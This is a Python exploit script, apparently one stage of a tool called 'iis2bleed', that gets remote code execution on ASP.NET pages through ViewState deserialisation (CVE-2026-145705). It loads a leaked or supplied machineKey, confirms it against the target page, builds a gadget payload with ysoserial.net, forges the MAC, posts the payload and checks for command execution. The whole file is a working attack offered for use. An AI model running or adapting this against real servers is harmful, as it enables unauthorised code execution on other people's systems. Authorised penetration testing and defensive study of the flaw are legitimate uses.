#!/usr/bin/env python3
# /// script
# requires-python = ">=3.9"
# dependencies = ["h2"]
# ///
"""iis2bleed RCE stage - ViewState deserialisation (CVE-2026-145705).

Consumes a machineKey (from a leak JSON or supplied directly), confirms it is
live against the target page, signs an ObjectStateFormatter payload around a
gadget, posts it, and optionally checks a proof command.

Key provenance is recorded: a key from --from-leak is *leaked*; a key from
--validation-key is *supplied* and the run is a gadget run, not a CVE exploit.

Usage:
    iis2bleed_rce.py https://host/app/page.aspx --from-leak result.json \
        --ysoserial-cmd "<cmd: JSON in, base64 unsigned payload out>" \
        --command "cmd /c whoami" --proof-cmd "<proof command>"
"""

import argparse
import json
import re
import shlex
import subprocess
import sys
from urllib.parse import urlencode, urlsplit

import iis2bleed_core as core

_INPUT_RE = re.compile(r"<input\b[^>]*>", re.IGNORECASE)
_ATTR_RE = re.compile(r'([A-Za-z0-9_-]+)\s*=\s*"([^"]*)"')


def log(msg):
    print(msg, flush=True)


def parse_form(html):
    """(hidden, submits, others, generator) from the page's input fields."""
    hidden, submits, others, generator = {}, {}, {}, None
    for tag in _INPUT_RE.findall(html):
        attrs = {k.lower(): v for k, v in _ATTR_RE.findall(tag)}
        name = attrs.get("name")
        value = attrs.get("value", "")
        kind = attrs.get("type", "text").lower()
        if name == "__VIEWSTATEGENERATOR":
            generator = value
        if not name:
            if attrs.get("id") == "__VIEWSTATEGENERATOR" and value:
                generator = value
            continue
        if kind == "hidden":
            hidden[name] = value
        elif kind in ("submit", "button", "image"):
            submits[name] = value
        else:
            others[name] = value
    return hidden, submits, others, generator


def ysoserial_unsigned(args, generator, algorithm):
    """Unsigned LosFormatter payload from ysoserial or a prebuilt source."""
    request = {"gadget": args.gadget, "command": args.command,
               "generator": generator, "validationalg": algorithm}
    if args.ysoserial:
        cmd = [args.ysoserial, "-p", "ViewState", "-g", args.gadget,
               "-c", args.command, f"--generator={generator}",
               f"--validationalg={algorithm}",
               f"--validationkey={'00' * 32}", "--showraw"]
        proc = subprocess.run(cmd, capture_output=True, text=True)
        if proc.returncode != 0:
            raise SystemExit(f"[!] ysoserial failed: {proc.stderr.strip()[:400]}")
        raw = __import__("base64").b64decode(proc.stdout.strip())
        mac_len = core.MAC_ALGORITHMS[algorithm][1]
        return raw[:-mac_len]
    if args.ysoserial_cmd:
        proc = subprocess.run(args.ysoserial_cmd, shell=True,
                              input=json.dumps(request),
                              capture_output=True, text=True)
        if proc.returncode != 0:
            raise SystemExit(f"[!] ysoserial-cmd failed: {proc.stderr.strip()[:400]}")
        return __import__("base64").b64decode(proc.stdout.strip())
    if args.upayload_file:
        with open(args.upayload_file) as handle:
            return __import__("base64").b64decode(handle.read().strip())
    if args.upayload:
        return __import__("base64").b64decode(args.upayload)
    raise SystemExit("[!] provide --upayload, --upayload-file, --ysoserial "
                     "or --ysoserial-cmd")


def post_form(host, port, tls, path, fields, timeout=15.0, insecure=False):
    """POST an urlencoded form over HTTP/1.1. Returns (status, body)."""
    sock = core.open_tcp(host, port, tls, timeout, insecure)
    try:
        body = urlencode(fields).encode()
        request = (f"POST {path} HTTP/1.1\r\n"
                   f"Host: {core.authority(host, port, tls)}\r\n"
                   f"User-Agent: {core.USER_AGENT}\r\n"
                   f"Content-Type: application/x-www-form-urlencoded\r\n"
                   f"Content-Length: {len(body)}\r\n"
                   f"Connection: close\r\n\r\n").encode()
        sock.sendall(request + body)
        buf = bytearray()
        while True:
            chunk = sock.recv(16384)
            if not chunk:
                break
            buf.extend(chunk)
            if len(buf) > 4 * 1024 * 1024:
                break
    finally:
        sock.close()
    status, _headers, response_body = core.split_http1(bytes(buf), 4 * 1024 * 1024)
    return status, response_body


def load_leak(path):
    with open(path) as handle:
        data = json.load(handle)
    keys = {}
    for name in ("validationKey", "decryptionKey"):
        values = (data.get("leaks") or {}).get(name) or []
        if values:
            keys[name] = values[0]
    return keys


def build_parser():
    p = argparse.ArgumentParser(description="ViewState RCE stage for iis2bleed.")
    p.add_argument("target", help="ASP.NET page URL")
    p.add_argument("--from-leak", metavar="JSON", help="leak result JSON")
    p.add_argument("--validation-key", help="machineKey validationKey (hex)")
    p.add_argument("--generator", help="__VIEWSTATEGENERATOR (hex); auto")
    p.add_argument("--command", default="cmd /c whoami")
    p.add_argument("--gadget", default="TypeConfuseDelegate")
    p.add_argument("--upayload", help="prebuilt unsigned LosFormatter payload (base64)")
    p.add_argument("--upayload-file",
                   help="file containing the unsigned payload (base64)")
    p.add_argument("--ysoserial", help="local ysoserial.net executable")
    p.add_argument("--ysoserial-cmd",
                   help="shell command: JSON on stdin -> base64 unsigned payload")
    p.add_argument("--proof-cmd", help="command run after delivery; exit 0 = proof")
    p.add_argument("--proof-retries", type=int, default=6,
                   help="proof attempts (the spawned process may lag the response)")
    p.add_argument("--proof-delay", type=float, default=2.0,
                   help="seconds between proof attempts")
    p.add_argument("--insecure", action="store_true")
    p.add_argument("--timeout", type=float, default=15.0)
    p.add_argument("--force", action="store_true",
                   help="continue when the preflight key check fails")
    p.add_argument("--dry-run", action="store_true")
    return p


def run(args, validation_key, provenance):
    parsed = urlsplit(args.target if "//" in args.target else "//" + args.target,
                      scheme="https")
    tls = parsed.scheme == "https"
    host = parsed.hostname
    port = parsed.port or (443 if tls else 80)
    path = parsed.path or "/"

    log(f"[*] iis2bleed RCE - {host}:{port} page {path}")
    log(f"[i] key provenance: {provenance}")
    if "supplied" in provenance:
        log("[i] A key you already hold makes this a gadget run, not a CVE "
            "exploit: the vulnerability is the leak that reveals the key.")

    html = core.http1_page(host, port, path, tls=tls, insecure=args.insecure,
                           timeout=args.timeout)
    if html is None:
        log("[!] could not fetch the target page")
        return 1
    hidden, submits, others, generator = parse_form(html)
    generator = (args.generator or generator or "").rjust(8, "0")
    if not generator:
        log("[!] no __VIEWSTATEGENERATOR on the page; pass --generator")
        return 1

    viewstate = core.VIEWSTATE_FIELD_RE.search(html)
    if not viewstate:
        log("[!] page has no __VIEWSTATE")
        return 1
    try:
        master = bytes.fromhex(validation_key)
    except ValueError:
        log("[!] validation key is not hex")
        return 1
    scheme = core.verify_viewstate(viewstate.group(1), validation_key,
                                   generator, path)
    if scheme:
        log(f"[+] Preflight: key is LIVE for this page "
            f"({scheme['compatibility_mode']}, {scheme['validation_algorithm']})")
    else:
        log("[-] Preflight: the key did not reproduce this page's MAC")
        if not args.force:
            return 1
    algorithm = (scheme or {}).get("validation_algorithm", "HMACSHA256")

    data = ysoserial_unsigned(args, generator, algorithm)
    log(f"[i] Unsigned LosFormatter payload ({len(data)} B)")
    mac, info = core.sign_viewstate(data, master, generator, path,
                                    scheme or {"compatibility_mode": "Framework20SP1/SP2",
                                               "validation_algorithm": algorithm,
                                               "mac_key_modifier": "generator-le32"})
    import base64
    fields = dict(hidden)
    fields["__VIEWSTATEGENERATOR"] = generator
    fields["__VIEWSTATE"] = base64.b64encode(data + mac).decode()
    fields.update(submits)
    for name, value in others.items():
        fields.setdefault(name, value)

    if args.dry_run:
        log("[i] dry run; fields: " + ", ".join(sorted(fields)))
        return 0

    status, body = post_form(host, port, tls, path, fields,
                             timeout=args.timeout, insecure=args.insecure)
    log(f"[i] POST {path} -> HTTP {status} ({len(body)} B)")
    if status and status >= 500:
        log("    (a 500 after deserialisation is normal when the gadget runs "
            "before the page completes)")

    if args.proof_cmd:
        attempts = max(1, args.proof_retries)
        for attempt in range(1, attempts + 1):
            log(f"[*] Proof ({attempt}/{attempts}): {args.proof_cmd}")
            proc = subprocess.run(args.proof_cmd, shell=True,
                                  capture_output=True, text=True)
            if proc.stdout.strip():
                log(proc.stdout.rstrip())
            if proc.returncode == 0:
                log("[+] Proof passed")
                return 0
            if attempt < attempts:
                import time
                time.sleep(args.proof_delay)
        log("[-] Proof failed - no code execution evidence")
        return 1
    return 0


def main():
    parser = build_parser()
    args = parser.parse_args()
    validation_key, provenance = args.validation_key, "supplied (--validation-key)"
    if args.from_leak:
        keys = load_leak(args.from_leak)
        if not validation_key:
            validation_key = keys.get("validationKey")
            provenance = f"leaked ({args.from_leak})"
    if not validation_key:
        parser.error("--validation-key or --from-leak is required")
    return run(args, validation_key, provenance)


if __name__ == "__main__":
    sys.exit(main())
